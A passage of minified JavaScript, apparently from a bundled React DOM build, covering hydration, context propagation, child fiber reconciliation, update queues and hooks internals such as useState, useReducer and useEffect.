e=x.stateNode,t=x.type,a=x.memoizedProps;switch(e[p0]=x,e[G0]=a,t){case"dialog":Y("cancel",e),Y("close",e);break;case"iframe":case"object":case"embed":Y("load",e);break;case"video":case"audio":for(t=0;t<Fa.length;t++)Y(Fa[t],e);break;case"source":Y("error",e);break;case"img":case"image":case"link":Y("error",e),Y("load",e);break;case"details":Y("toggle",e);break;case"input":Y("invalid",e),Oi(e,a.value,a.defaultValue,a.checked,a.defaultChecked,a.type,a.name,!0);break;case"select":Y("invalid",e);break;case"textarea":Y("invalid",e),Ri(e,a.value,a.defaultValue,a.children)}t=a.children,typeof t!="string"&&typeof t!="number"&&typeof t!="bigint"||e.textContent===""+t||a.suppressHydrationWarning===!0||jr(e.textContent,t)?(a.popover!=null&&(Y("beforetoggle",e),Y("toggle",e)),a.onScroll!=null&&Y("scroll",e),a.onScrollEnd!=null&&Y("scrollend",e),a.onClick!=null&&(e.onclick=zx),e=!0):e=!1,e||fe(x,!0)}function d8(x){for(b0=x.return;b0;)switch(b0.tag){case 5:case 31:case 13:ox=!1;return;case 27:case 3:ox=!0;return;default:b0=b0.return}}function Qe(x){if(x!==b0)return!1;if(!X)return d8(x),X=!0,!1;var e=x.tag,t;if((t=e!==3&&e!==27)&&((t=e===5)&&(t=x.type,t=!(t!=="form"&&t!=="button")||eo(x.type,x.memoizedProps)),t=!t),t&&n0&&fe(x),d8(x),e===13){if(x=x.memoizedState,x=x!==null?x.dehydrated:null,!x)throw Error(b(317));n0=ai(x)}else if(e===31){if(x=x.memoizedState,x=x!==null?x.dehydrated:null,!x)throw Error(b(317));n0=ai(x)}else e===27?(e=n0,Ae(x.type)?(x=no,no=null,n0=x):n0=e):n0=b0?ix(x.stateNode.nextSibling):null;return!0}function Te(){n0=b0=null,X=!1}function Vn(){var x=le;return x!==null&&(L0===null?L0=x:L0.push.apply(L0,x),le=null),x}function Ca(x){le===null?le=[x]:le.push(x)}var M9=hx(null),Le=null,_x=null;function Zx(x,e,t){t0(M9,e._currentValue),e._currentValue=t}function Ox(x){x._currentValue=M9.current,y0(M9)}function z9(x,e,t){for(;x!==null;){var a=x.alternate;if((x.childLanes&e)!==e?(x.childLanes|=e,a!==null&&(a.childLanes|=e)):a!==null&&(a.childLanes&e)!==e&&(a.childLanes|=e),x===t)break;x=x.return}}function _9(x,e,t,a){var l=x.child;for(l!==null&&(l.return=x);l!==null;){var n=l.dependencies;if(n!==null){var o=l.child;n=n.firstContext;x:for(;n!==null;){var c=n;n=l;for(var i=0;i<e.length;i++)if(c.context===e[i]){n.lanes|=t,c=n.alternate,c!==null&&(c.lanes|=t),z9(n.return,t,x),a||(o=null);break x}n=c.next}}else if(l.tag===18){if(o=l.return,o===null)throw Error(b(341));o.lanes|=t,n=o.alternate,n!==null&&(n.lanes|=t),z9(o,t,x),o=null}else o=l.child;if(o!==null)o.return=l;else for(o=l;o!==null;){if(o===x){o=null;break}if(l=o.sibling,l!==null){l.return=o.return,o=l;break}o=o.return}l=o}}function St(x,e,t,a){x=null;for(var l=e,n=!1;l!==null;){if(!n){if((l.flags&524288)!==0)n=!0;else if((l.flags&262144)!==0)break}if(l.tag===10){var o=l.alternate;if(o===null)throw Error(b(387));if(o=o.memoizedProps,o!==null){var c=l.type;J0(l.pendingProps.value,o.value)||(x!==null?x.push(c):x=[c])}}else if(l===pl.current){if(o=l.alternate,o===null)throw Error(b(387));o.memoizedState.memoizedState!==l.memoizedState.memoizedState&&(x!==null?x.push(va):x=[va])}l=l.return}x!==null&&_9(e,x,t,a),e.flags|=262144}function _l(x){for(x=x.firstContext;x!==null;){if(!J0(x.context._currentValue,x.memoizedValue))return!0;x=x.next}return!1}function we(x){Le=x,_x=null,x=x.dependencies,x!==null&&(x.firstContext=null)}function S0(x){return ou(Le,x)}function xl(x,e){return Le===null&&we(x),ou(x,e)}function ou(x,e){var t=e._currentValue;if(e={context:e,memoizedValue:t,next:null},_x===null){if(x===null)throw Error(b(308));_x=e,x.dependencies={lanes:0,firstContext:e},x.flags|=524288}else _x=_x.next=e;return t}var f6=typeof AbortController<"u"?AbortController:function(){var x=[],e=this.signal={aborted:!1,addEventListener:function(t,a){x.push(a)}};this.abort=function(){e.aborted=!0,x.forEach(function(t){return t()})}},B6=F0.unstable_scheduleCallback,d6=F0.unstable_NormalPriority,C0={$$typeof:Mx,Consumer:null,Provider:null,_currentValue:null,_currentValue2:null,_threadCount:0};function bo(){return{controller:new f6,data:new Map,refCount:0}}function Ma(x){x.refCount--,x.refCount===0&&B6(d6,function(){x.controller.abort()})}var ea=null,U9=0,At=0,rt=null;function C6(x,e){if(ea===null){var t=ea=[];U9=0,At=$o(),rt={status:"pending",value:void 0,then:function(a){t.push(a)}}}return U9++,e.then(C8,C8),e}function C8(){if(--U9===0&&ea!==null){rt!==null&&(rt.status="fulfilled");var x=ea;ea=null,At=0,rt=null;for(var e=0;e<x.length;e++)(0,x[e])()}}function A6(x,e){var t=[],a={status:"pending",value:null,reason:null,then:function(l){t.push(l)}};return x.then(function(){a.status="fulfilled",a.value=e;for(var l=0;l<t.length;l++)(0,t[l])(e)},function(l){for(a.status="rejected",a.reason=l,l=0;l<t.length;l++)(0,t[l])(void 0)}),a}var A8=L.S;L.S=function(x,e){Fr=X0(),typeof e=="object"&&e!==null&&typeof e.then=="function"&&C6(x,e),A8!==null&&A8(x,e)};var be=hx(null);function So(){var x=be.current;return x!==null?x:e0.pooledCache}function dl(x,e){e===null?t0(be,be.current):t0(be,e.pool)}function cu(){var x=So();return x===null?null:{parent:C0._currentValue,pool:x}}var kt=Error(b(460)),ko=Error(b(474)),on=Error(b(542)),Ul={then:function(){}};function D8(x){return x=x.status,x==="fulfilled"||x==="rejected"}function iu(x,e,t){switch(t=x[t],t===void 0?x.push(e):t!==e&&(e.then(zx,zx),e=t),e.status){case"fulfilled":return e.value;case"rejected":throw x=e.reason,F8(x),x;default:if(typeof e.status=="string")e.then(zx,zx);else{if(x=e0,x!==null&&100<x.shellSuspendCounter)throw Error(b(482));x=e,x.status="pending",x.then(function(a){if(e.status==="pending"){var l=e;l.status="fulfilled",l.value=a}},function(a){if(e.status==="pending"){var l=e;l.status="rejected",l.reason=a}})}switch(e.status){case"fulfilled":return e.value;case"rejected":throw x=e.reason,F8(x),x}throw Se=e,kt}}function ve(x){try{var e=x._init;return e(x._payload)}catch(t){throw t!==null&&typeof t=="object"&&typeof t.then=="function"?(Se=t,kt):t}}var Se=null;function m8(){if(Se===null)throw Error(b(459));var x=Se;return Se=null,x}function F8(x){if(x===kt||x===on)throw Error(b(483))}var Et=null,Aa=0;function el(x){var e=Aa;return Aa+=1,Et===null&&(Et=[]),iu(Et,x,e)}function Yt(x,e){e=e.props.ref,x.ref=e!==void 0?e:null}function tl(x,e){throw e.$$typeof===as?Error(b(525)):(x=Object.prototype.toString.call(e),Error(b(31,x==="[object Object]"?"object with keys {"+Object.keys(e).join(", ")+"}":x)))}function uu(x){function e(s,u){if(x){var E=s.deletions;E===null?(s.deletions=[u],s.flags|=16):E.push(u)}}function t(s,u){if(!x)return null;for(;u!==null;)e(s,u),u=u.sibling;return null}function a(s){for(var u=new Map;s!==null;)s.key!==null?u.set(s.key,s):u.set(s.index,s),s=s.sibling;return u}function l(s,u){return s=Ux(s,u),s.index=0,s.sibling=null,s}function n(s,u,E){return s.index=E,x?(E=s.alternate,E!==null?(E=E.index,E<u?(s.flags|=67108866,u):E):(s.flags|=67108866,u)):(s.flags|=1048576,u)}function o(s){return x&&s.alternate===null&&(s.flags|=67108866),s}function c(s,u,E,B){return u===null||u.tag!==6?(u=Qn(E,s.mode,B),u.return=s,u):(u=l(u,E),u.return=s,u)}function i(s,u,E,B){var D=E.type;return D===Ke?d(s,u,E.props.children,B,E.key):u!==null&&(u.elementType===D||typeof D=="object"&&D!==null&&D.$$typeof===Xx&&ve(D)===u.type)?(u=l(u,E.props),Yt(u,E),u.return=s,u):(u=Bl(E.type,E.key,E.props,null,s.mode,B),Yt(u,E),u.return=s,u)}function r(s,u,E,B){return u===null||u.tag!==4||u.stateNode.containerInfo!==E.containerInfo||u.stateNode.implementation!==E.implementation?(u=Xn(E,s.mode,B),u.return=s,u):(u=l(u,E.children||[]),u.return=s,u)}function d(s,u,E,B,D){return u===null||u.tag!==7?(u=pe(E,s.mode,B,D),u.return=s,u):(u=l(u,E),u.return=s,u)}function C(s,u,E){if(typeof u=="string"&&u!==""||typeof u=="number"||typeof u=="bigint")return u=Qn(""+u,s.mode,E),u.return=s,u;if(typeof u=="object"&&u!==null){switch(u.$$typeof){case Xa:return E=Bl(u.type,u.key,u.props,null,s.mode,E),Yt(E,u),E.return=s,E;case Vt:return u=Xn(u,s.mode,E),u.return=s,u;case Xx:return u=ve(u),C(s,u,E)}if(Zt(u)||Gt(u))return u=pe(u,s.mode,E,null),u.return=s,u;if(typeof u.then=="function")return C(s,el(u),E);if(u.$$typeof===Mx)return C(s,xl(s,u),E);tl(s,u)}return null}function f(s,u,E,B){var D=u!==null?u.key:null;if(typeof E=="string"&&E!==""||typeof E=="number"||typeof E=="bigint")return D!==null?null:c(s,u,""+E,B);if(typeof E=="object"&&E!==null){switch(E.$$typeof){case Xa:return E.key===D?i(s,u,E,B):null;case Vt:return E.key===D?r(s,u,E,B):null;case Xx:return E=ve(E),f(s,u,E,B)}if(Zt(E)||Gt(E))return D!==null?null:d(s,u,E,B,null);if(typeof E.then=="function")return f(s,u,el(E),B);if(E.$$typeof===Mx)return f(s,u,xl(s,E),B);tl(s,E)}return null}function A(s,u,E,B,D){if(typeof B=="string"&&B!==""||typeof B=="number"||typeof B=="bigint")return s=s.get(E)||null,c(u,s,""+B,D);if(typeof B=="object"&&B!==null){switch(B.$$typeof){case Xa:return s=s.get(B.key===null?E:B.key)||null,i(u,s,B,D);case Vt:return s=s.get(B.key===null?E:B.key)||null,r(u,s,B,D);case Xx:return B=ve(B),A(s,u,E,B,D)}if(Zt(B)||Gt(B))return s=s.get(E)||null,d(u,s,B,D,null);if(typeof B.then=="function")return A(s,u,E,el(B),D);if(B.$$typeof===Mx)return A(s,u,E,xl(u,B),D);tl(u,B)}return null}function m(s,u,E,B){for(var D=null,y=null,F=u,g=u=0,p=null;F!==null&&g<E.length;g++){F.index>g?(p=F,F=null):p=F.sibling;var S=f(s,F,E[g],B);if(S===null){F===null&&(F=p);break}x&&F&&S.alternate===null&&e(s,F),u=n(S,u,g),y===null?D=S:y.sibling=S,y=S,F=p}if(g===E.length)return t(s,F),X&&Tx(s,g),D;if(F===null){for(;g<E.length;g++)F=C(s,E[g],B),F!==null&&(u=n(F,u,g),y===null?D=F:y.sibling=F,y=F);return X&&Tx(s,g),D}for(F=a(F);g<E.length;g++)p=A(F,s,g,E[g],B),p!==null&&(x&&p.alternate!==null&&F.delete(p.key===null?g:p.key),u=n(p,u,g),y===null?D=p:y.sibling=p,y=p);return x&&F.forEach(function(z){return e(s,z)}),X&&Tx(s,g),D}function h(s,u,E,B){if(E==null)throw Error(b(151));for(var D=null,y=null,F=u,g=u=0,p=null,S=E.next();F!==null&&!S.done;g++,S=E.next()){F.index>g?(p=F,F=null):p=F.sibling;var z=f(s,F,S.value,B);if(z===null){F===null&&(F=p);break}x&&F&&z.alternate===null&&e(s,F),u=n(z,u,g),y===null?D=z:y.sibling=z,y=z,F=p}if(S.done)return t(s,F),X&&Tx(s,g),D;if(F===null){for(;!S.done;g++,S=E.next())S=C(s,S.value,B),S!==null&&(u=n(S,u,g),y===null?D=S:y.sibling=S,y=S);return X&&Tx(s,g),D}for(F=a(F);!S.done;g++,S=E.next())S=A(F,s,g,S.value,B),S!==null&&(x&&S.alternate!==null&&F.delete(S.key===null?g:S.key),u=n(S,u,g),y===null?D=S:y.sibling=S,y=S);return x&&F.forEach(function(O){return e(s,O)}),X&&Tx(s,g),D}function v(s,u,E,B){if(typeof E=="object"&&E!==null&&E.type===Ke&&E.key===null&&(E=E.props.children),typeof E=="object"&&E!==null){switch(E.$$typeof){case Xa:x:{for(var D=E.key;u!==null;){if(u.key===D){if(D=E.type,D===Ke){if(u.tag===7){t(s,u.sibling),B=l(u,E.props.children),B.return=s,s=B;break x}}else if(u.elementType===D||typeof D=="object"&&D!==null&&D.$$typeof===Xx&&ve(D)===u.type){t(s,u.sibling),B=l(u,E.props),Yt(B,E),B.return=s,s=B;break x}t(s,u);break}else e(s,u);u=u.sibling}E.type===Ke?(B=pe(E.props.children,s.mode,B,E.key),B.return=s,s=B):(B=Bl(E.type,E.key,E.props,null,s.mode,B),Yt(B,E),B.return=s,s=B)}return o(s);case Vt:x:{for(D=E.key;u!==null;){if(u.key===D)if(u.tag===4&&u.stateNode.containerInfo===E.containerInfo&&u.stateNode.implementation===E.implementation){t(s,u.sibling),B=l(u,E.children||[]),B.return=s,s=B;break x}else{t(s,u);break}else e(s,u);u=u.sibling}B=Xn(E,s.mode,B),B.return=s,s=B}return o(s);case Xx:return E=ve(E),v(s,u,E,B)}if(Zt(E))return m(s,u,E,B);if(Gt(E)){if(D=Gt(E),typeof D!="function")throw Error(b(150));return E=D.call(E),h(s,u,E,B)}if(typeof E.then=="function")return v(s,u,el(E),B);if(E.$$typeof===Mx)return v(s,u,xl(s,E),B);tl(s,E)}return typeof E=="string"&&E!==""||typeof E=="number"||typeof E=="bigint"?(E=""+E,u!==null&&u.tag===6?(t(s,u.sibling),B=l(u,E),B.return=s,s=B):(t(s,u),B=Qn(E,s.mode,B),B.return=s,s=B),o(s)):t(s,u)}return function(s,u,E,B){try{Aa=0;var D=v(s,u,E,B);return Et=null,D}catch(F){if(F===kt||F===on)throw F;var y=q0(29,F,null,s.mode);return y.lanes=B,y.return=s,y}finally{}}}var Me=uu(!0),ru=uu(!1),Vx=!1;function To(x){x.updateQueue={baseState:x.memoizedState,firstBaseUpdate:null,lastBaseUpdate:null,shared:{pending:null,lanes:0,hiddenCallbacks:null},callbacks:null}}function O9(x,e){x=x.updateQueue,e.updateQueue===x&&(e.updateQueue={baseState:x.baseState,firstBaseUpdate:x.firstBaseUpdate,lastBaseUpdate:x.lastBaseUpdate,shared:x.shared,callbacks:null})}function ne(x){return{lane:x,tag:0,payload:null,callback:null,next:null}}function oe(x,e,t){var a=x.updateQueue;if(a===null)return null;if(a=a.shared,(K&2)!==0){var l=a.pending;return l===null?e.next=e:(e.next=l.next,l.next=e),a.pending=e,e=Ml(x),eu(x,null,t),e}return nn(x,a,e,t),Ml(x)}function ta(x,e,t){if(e=e.updateQueue,e!==null&&(e=e.shared,(t&4194048)!==0)){var a=e.lanes;a&=x.pendingLanes,t|=a,e.lanes=t,ki(x,t)}}function Zn(x,e){var t=x.updateQueue,a=x.alternate;if(a!==null&&(a=a.updateQueue,t===a)){var l=null,n=null;if(t=t.firstBaseUpdate,t!==null){do{var o={lane:t.lane,tag:t.tag,payload:t.payload,callback:null,next:null};n===null?l=n=o:n=n.next=o,t=t.next}while(t!==null);n===null?l=n=e:n=n.next=e}else l=n=e;t={baseState:a.baseState,firstBaseUpdate:l,lastBaseUpdate:n,shared:a.shared,callbacks:a.callbacks},x.updateQueue=t;return}x=t.lastBaseUpdate,x===null?t.firstBaseUpdate=e:x.next=e,t.lastBaseUpdate=e}var N9=!1;function aa(){if(N9){var x=rt;if(x!==null)throw x}}function la(x,e,t,a){N9=!1;var l=x.updateQueue;Vx=!1;var n=l.firstBaseUpdate,o=l.lastBaseUpdate,c=l.shared.pending;if(c!==null){l.shared.pending=null;var i=c,r=i.next;i.next=null,o===null?n=r:o.next=r,o=i;var d=x.alternate;d!==null&&(d=d.updateQueue,c=d.lastBaseUpdate,c!==o&&(c===null?d.firstBaseUpdate=r:c.next=r,d.lastBaseUpdate=i))}if(n!==null){var C=l.baseState;o=0,d=r=i=null,c=n;do{var f=c.lane&-536870913,A=f!==c.lane;if(A?(q&f)===f:(a&f)===f){f!==0&&f===At&&(N9=!0),d!==null&&(d=d.next={lane:0,tag:c.tag,payload:c.payload,callback:null,next:null});x:{var m=x,h=c;f=e;var v=t;switch(h.tag){case 1:if(m=h.payload,typeof m=="function"){C=m.call(v,C,f);break x}C=m;break x;case 3:m.flags=m.flags&-65537|128;case 0:if(m=h.payload,f=typeof m=="function"?m.call(v,C,f):m,f==null)break x;C=o0({},C,f);break x;case 2:Vx=!0}}f=c.callback,f!==null&&(x.flags|=64,A&&(x.flags|=8192),A=l.callbacks,A===null?l.callbacks=[f]:A.push(f))}else A={lane:f,tag:c.tag,payload:c.payload,callback:c.callback,next:null},d===null?(r=d=A,i=C):d=d.next=A,o|=f;if(c=c.next,c===null){if(c=l.shared.pending,c===null)break;A=c,c=A.next,A.next=null,l.lastBaseUpdate=A,l.shared.pending=null}}while(!0);d===null&&(i=C),l.baseState=i,l.firstBaseUpdate=r,l.lastBaseUpdate=d,n===null&&(l.shared.lanes=0),de|=o,x.lanes=o,x.memoizedState=C}}function Eu(x,e){if(typeof x!="function")throw Error(b(191,x));x.call(e)}function su(x,e){var t=x.callbacks;if(t!==null)for(x.callbacks=null,x=0;x<t.length;x++)Eu(t[x],e)}var Dt=hx(null),Ol=hx(0);function h8(x,e){x=jx,t0(Ol,x),t0(Dt,e),jx=x|e.baseLanes}function R9(){t0(Ol,jx),t0(Dt,Dt.current)}function wo(){jx=Ol.current,y0(Dt),y0(Ol)}var $0=hx(null),cx=null;function Kx(x){var e=x.alternate;t0(s0,s0.current&1),t0($0,x),cx===null&&(e===null||Dt.current!==null||e.memoizedState!==null)&&(cx=x)}function L9(x){t0(s0,s0.current),t0($0,x),cx===null&&(cx=x)}function fu(x){x.tag===22?(t0(s0,s0.current),t0($0,x),cx===null&&(cx=x)):Jx(x)}function Jx(){t0(s0,s0.current),t0($0,$0.current)}function P0(x){y0($0),cx===x&&(cx=null),y0(s0)}var s0=hx(0);function Nl(x){for(var e=x;e!==null;){if(e.tag===13){var t=e.memoizedState;if(t!==null&&(t=t.dehydrated,t===null||ao(t)||lo(t)))return e}else if(e.tag===19&&(e.memoizedProps.revealOrder==="forwards"||e.memoizedProps.revealOrder==="backwards"||e.memoizedProps.revealOrder==="unstable_legacy-backwards"||e.memoizedProps.revealOrder==="together")){if((e.flags&128)!==0)return e}else if(e.child!==null){e.child.return=e,e=e.child;continue}if(e===x)break;for(;e.sibling===null;){if(e.return===null||e.return===x)return null;e=e.return}e.sibling.return=e.return,e=e.sibling}return null}var Lx=0,j=null,x0=null,B0=null,Rl=!1,st=!1,ze=!1,Ll=0,Da=0,ft=null,D6=0;function r0(){throw Error(b(321))}function Mo(x,e){if(e===null)return!1;for(var t=0;t<e.length&&t<x.length;t++)if(!J0(x[t],e[t]))return!1;return!0}function zo(x,e,t,a,l,n){return Lx=n,j=e,e.memoizedState=null,e.updateQueue=null,e.lanes=0,L.H=x===null||x.memoizedState===null?qu:Po,ze=!1,n=t(a,l),ze=!1,st&&(n=du(e,t,a,l)),Bu(x),n}function Bu(x){L.H=ma;var e=x0!==null&&x0.next!==null;if(Lx=0,B0=x0=j=null,Rl=!1,Da=0,ft=null,e)throw Error(b(300));x===null||A0||(x=x.dependencies,x!==null&&_l(x)&&(A0=!0))}function du(x,e,t,a){j=x;var l=0;do{if(st&&(ft=null),Da=0,st=!1,25<=l)throw Error(b(301));if(l+=1,B0=x0=null,x.updateQueue!=null){var n=x.updateQueue;n.lastEffect=null,n.events=null,n.stores=null,n.memoCache!=null&&(n.memoCache.index=0)}L.H=Qu,n=e(t,a)}while(st);return n}function m6(){var x=L.H,e=x.useState()[0];return e=typeof e.then=="function"?za(e):e,x=x.useState()[0],(x0!==null?x0.memoizedState:null)!==x&&(j.flags|=1024),e}function _o(){var x=Ll!==0;return Ll=0,x}function Uo(x,e,t){e.updateQueue=x.updateQueue,e.flags&=-2053,x.lanes&=~t}function Oo(x){if(Rl){for(x=x.memoizedState;x!==null;){var e=x.queue;e!==null&&(e.pending=null),x=x.next}Rl=!1}Lx=0,B0=x0=j=null,st=!1,Da=Ll=0,ft=null}function _0(){var x={memoizedState:null,baseState:null,baseQueue:null,queue:null,next:null};return B0===null?j.memoizedState=B0=x:B0=B0.next=x,B0}function f0(){if(x0===null){var x=j.alternate;x=x!==null?x.memoizedState:null}else x=x0.next;var e=B0===null?j.memoizedState:B0.next;if(e!==null)B0=e,x0=x;else{if(x===null)throw j.alternate===null?Error(b(467)):Error(b(310));x0=x,x={memoizedState:x0.memoizedState,baseState:x0.baseState,baseQueue:x0.baseQueue,queue:x0.queue,next:null},B0===null?j.memoizedState=B0=x:B0=B0.next=x}return B0}function cn(){return{lastEffect:null,events:null,stores:null,memoCache:null}}function za(x){var e=Da;return Da+=1,ft===null&&(ft=[]),x=iu(ft,x,e),e=j,(B0===null?e.memoizedState:B0.next)===null&&(e=e.alternate,L.H=e===null||e.memoizedState===null?qu:Po),x}function un(x){if(x!==null&&typeof x=="object"){if(typeof x.then=="function")return za(x);if(x.$$typeof===Mx)return S0(x)}throw Error(b(438,String(x)))}function No(x){var e=null,t=j.updateQueue;if(t!==null&&(e=t.memoCache),e==null){var a=j.alternate;a!==null&&(a=a.updateQueue,a!==null&&(a=a.memoCache,a!=null&&(e={data:a.data.map(function(l){return l.slice()}),index:0})))}if(e==null&&(e={data:[],index:0}),t===null&&(t=cn(),j.updateQueue=t),t.memoCache=e,t=e.data[e.index],t===void 0)for(t=e.data[e.index]=Array(x),a=0;a<x;a++)t[a]=ls;return e.index++,t}function Hx(x,e){return typeof e=="function"?e(x):e}function Cl(x){var e=f0();return Ro(e,x0,x)}function Ro(x,e,t){var a=x.queue;if(a===null)throw Error(b(311));a.lastRenderedReducer=t;var l=x.baseQueue,n=a.pending;if(n!==null){if(l!==null){var o=l.next;l.next=n.next,n.next=o}e.baseQueue=l=n,a.pending=null}if(n=x.baseState,l===null)x.memoizedState=n;else{e=l.next;var c=o=null,i=null,r=e,d=!1;do{var C=r.lane&-536870913;if(C!==r.lane?(q&C)===C:(Lx&C)===C){var f=r.revertLane;if(f===0)i!==null&&(i=i.next={lane:0,revertLane:0,gesture:null,action:r.action,hasEagerState:r.hasEagerState,eagerState:r.eagerState,next:null}),C===At&&(d=!0);else if((Lx&f)===f){r=r.next,f===At&&(d=!0);continue}else C={lane:0,revertLane:r.revertLane,gesture:null,action:r.action,hasEagerState:r.hasEagerState,eagerState:r.eagerState,next:null},i===null?(c=i=C,o=n):i=i.next=C,j.lanes|=f,de|=f;C=r.action,ze&&t(n,C),n=r.hasEagerState?r.eagerState:t(n,C)}else f={lane:C,revertLane:r.revertLane,gesture:r.gesture,action:r.action,hasEagerState:r.hasEagerState,eagerState:r.eagerState,next:null},i===null?(c=i=f,o=n):i=i.next=f,j.lanes|=C,de|=C;r=r.next}while(r!==null&&r!==e);if(i===null?o=n:i.next=c,!J0(n,x.memoizedState)&&(A0=!0,d&&(t=rt,t!==null)))throw t;x.memoizedState=n,x.baseState=o,x.baseQueue=i,a.lastRenderedState=n}return l===null&&(a.lanes=0),[x.memoizedState,a.dispatch]}function Kn(x){var e=f0(),t=e.queue;if(t===null)throw Error(b(311));t.lastRenderedReducer=x;var a=t.dispatch,l=t.pending,n=e.memoizedState;if(l!==null){t.pending=null;var o=l=l.next;do n=x(n,o.action),o=o.next;while(o!==l);J0(n,e.memoizedState)||(A0=!0),e.memoizedState=n,e.baseQueue===null&&(e.baseState=n),t.lastRenderedState=n}return[n,a]}function Cu(x,e,t){var a=j,l=f0(),n=X;if(n){if(t===void 0)throw Error(b(407));t=t()}else t=e();var o=!J0((x0||l).memoizedState,t);if(o&&(l.memoizedState=t,A0=!0),l=l.queue,Lo(mu.bind(null,a,l,x),[x]),l.getSnapshot!==e||o||B0!==null&&B0.memoizedState.tag&1){if(a.flags|=2048,mt(9,{destroy:void 0},Du.bind(null,a,l,t,e),null),e0===null)throw Error(b(349));n||(Lx&127)!==0||Au(a,e,t)}return t}function Au(x,e,t){x.flags|=16384,x={getSnapshot:e,value:t},e=j.updateQueue,e===null?(e=cn(),j.updateQueue=e,e.stores=[x]):(t=e.stores,t===null?e.stores=[x]:t.push(x))}function Du(x,e,t,a){e.value=t,e.getSnapshot=a,Fu(e)&&hu(x)}function mu(x,e,t){return t(function(){Fu(e)&&hu(x)})}function Fu(x){var e=x.getSnapshot;x=x.value;try{var t=e();return!J0(x,t)}catch{return!0}}function hu(x){var e=Re(x,2);e!==null&&H0(e,x,2)}function H9(x){var e=_0();if(typeof x=="function"){var t=x;if(x=t(),ze){Wx(!0);try{t()}finally{Wx(!1)}}}return e.memoizedState=e.baseState=x,e.queue={pending:null,lanes:0,dispatch:null,lastRenderedReducer:Hx,lastRenderedState:x},e}function vu(x,e,t,a){return x.baseState=t,Ro(x,x0,typeof a=="function"?a:Hx)}function F6(x,e,t,a,l){if(En(x))throw Error(b(485));if(x=e.action,x!==null){var n={payload:l,action:x,next:null,isTransition:!0,status:"pending",value:null,reason:null,listeners:[],then:function(o){n.listeners.push(o)}};L.T!==null?t(!0):n.isTransition=!1,a(n),t=e.pending,t===null?(n.next=e.pending=n,yu(e,n)):(n.next=t.next,e.pending=t.next=n)}}function yu(x,e){var t=e.action,a=e.payload,l=x.state;if(e.isTransition){var n=L.T,o={};L.T=o;try{var c=t(l,a),i=L.S;i!==null&&i(o,c),v8(x,e,c)}catch(r){G9(x,e,r)}finally{n!==null&&o.types!==null&&(n.types=o.types),L.T=n}}else try{n=t(l,a),v8(x,e,n)}catch(r){G9(x,e,r)}}function v8(x,e,t){t!==null&&typeof t=="object"&&typeof t.then=="function"?t.then(function(a){y8(x,e,a)},function(a){return G9(x,e,a)}):y8(x,e,t)}function y8(x,e,t){e.status="fulfilled",e.value=t,gu(e),x.state=t,e=x.pending,e!==null&&(t=e.next,t===e?x.pending=null:(t=t.next,e.next=t,yu(x,t)))}function G9(x,e,t){var a=x.pending;if(x.pending=null,a!==null){a=a.next;do e.status="rejected",e.reason=t,gu(e),e=e.next;while(e!==a)}x.action=null}function gu(x){x=x.listeners;for(var e=0;e<x.length;e++)(0,x[e])()}function pu(x,e){return e}function g8(x,e){if(X){var t=e0.formState;if(t!==null){x:{var a=j;if(X){if(n0){e:{for(var l=n0,n=ox;l.nodeType!==8;){if(!n){l=null;break e}if(l=ix(l.nextSibling),l===null){l=null;break e}}n=l.data,l=n==="F!"||n==="F"?l:null}if(l){n0=ix(l.nextSibling),a=l.data==="F!";break x}}fe(a)}a=!1}a&&(e=t[0])}}return t=_0(),t.memoizedState=t.baseState=e,a={pending:null,lanes:0,dispatch:null,lastRenderedReducer:pu,lastRenderedState:e},t.queue=a,t=ju.bind(null,j,a),a.dispatch=t,a=H9(!1),n=Yo.bind(null,j,!1,a.queue),a=_0(),l={state:e,dispatch:null,action:x,pending:null},a.queue=l,t=F6.bind(null,j,l,n,t),l.dispatch=t,a.memoizedState=x,[e,t,!1]}function p8(x){var e=f0();return bu(e,x0,x)}function bu(x,e,t){if(e=Ro(x,e,pu)[0],x=Cl(Hx)[0],typeof e=="object"&&e!==null&&typeof e.then=="function")try{var a=za(e)}catch(o){throw o===kt?on:o}else a=e;e=f0();var l=e.queue,n=l.dispatch;return t!==e.memoizedState&&(j.flags|=2048,mt(9,{destroy:void 0},h6.bind(null,l,t),null)),[a,n,x]}function h6(x,e){x.action=e}function b8(x){var e=f0(),t=x0;if(t!==null)return bu(e,t,x);f0(),e=e.memoizedState,t=f0();var a=t.queue.dispatch;return t.memoizedState=x,[e,a,!1]}function mt(x,e,t,a){return x={tag:x,create:t,deps:a,inst:e,next:null},e=j.updateQueue,e===null&&(e=cn(),j.updateQueue=e),t=e.lastEffect,t===null?e.lastEffect=x.next=x:(a=t.next,t.next=x,x.next=a,e.lastEffect=x),x}function Su(){return f0().memoizedState}function Al(x,e,t,a){var l=_0();j.flags|=x,l.memoizedState=mt(1|e,{destroy:void 0},t,a===void 0?null:a)}function rn(x,e,t,a){var l=f0();a=a===void 0?null:a;var n=l.memoizedState.inst;x0!==null&&a!==null&&Mo(a,x0.memoizedState.deps)?l.memoizedState=mt(e,n,t,a):(j.flags|=x,l.memoizedState=mt(1|e,n,t,a))}function S8(x,e){Al(8390656,8,x,e)}function Lo(x,e){rn(2048,8,x,e)}function v6(x){j.flags|=4;var e=j.updateQueue;if(e===null)e=cn(),j.updateQueue=e,e.events=[x];else{var t=e.events;t===null?e.events=[x]:t.push(x)}}function ku(x){var e=f0().memoizedState;return v6({ref:e,nextImpl:x}),function(){if((K&2)!==0)throw Error(b(440));return e.impl.apply(void 0,arguments)}}function Tu(x,e){return rn(4,2,x,e)}function wu(x,e){return rn(4,4,x,e)}function Mu(x,e){if(typeof e=="function"){x=x();var t=e(x);return function(){typeof t=="function"?t():e(null)}}if(e!=null)return x=x(),e.current=x,function(){e.current=null}}function zu(x,e,t){t=t!=null?t.concat([x]):null,rn(4,4,Mu.bind(null,e,x),t)}function Ho(){}function _u(x,e){var t=f0();e=e===void 0?null:e;var a=t.memoizedState;return e!==null&&Mo(e,a[1])?a[0]:(t.memoizedState=[x,e],x)}function Uu(x,e){var t=f0();e=e===void 0?null:e;var a=t.memoizedState;if(e!==null&&Mo(e,a[1]))return a[0];if(a=x(),ze){Wx(!0);try{x()}finally{Wx(!1)}}return t.memoizedState=[a,e],a}function Go(x,e,t){return t===void 0||(Lx&1073741824)!==0&&(q&261930)===0?x.memoizedState=e:(x.memoizedState=t,x=vr(),j.lanes|=x,de|=x,t)}function Ou(x,e,t,a){return J0(t,e)?t:Dt.current!==null?(x=Go(x,t,a),J0(x,e)||(A0=!0),x):(Lx&42)===0||(Lx&1073741824)!==0&&(q&261930)===0?(A0=!0,x.memoizedState=t):(x=vr(),j.lanes|=x,de|=x,e)}function Nu(x,e,t,a,l){var n=J.p;J.p=n!==0&&8>n?n:8;var 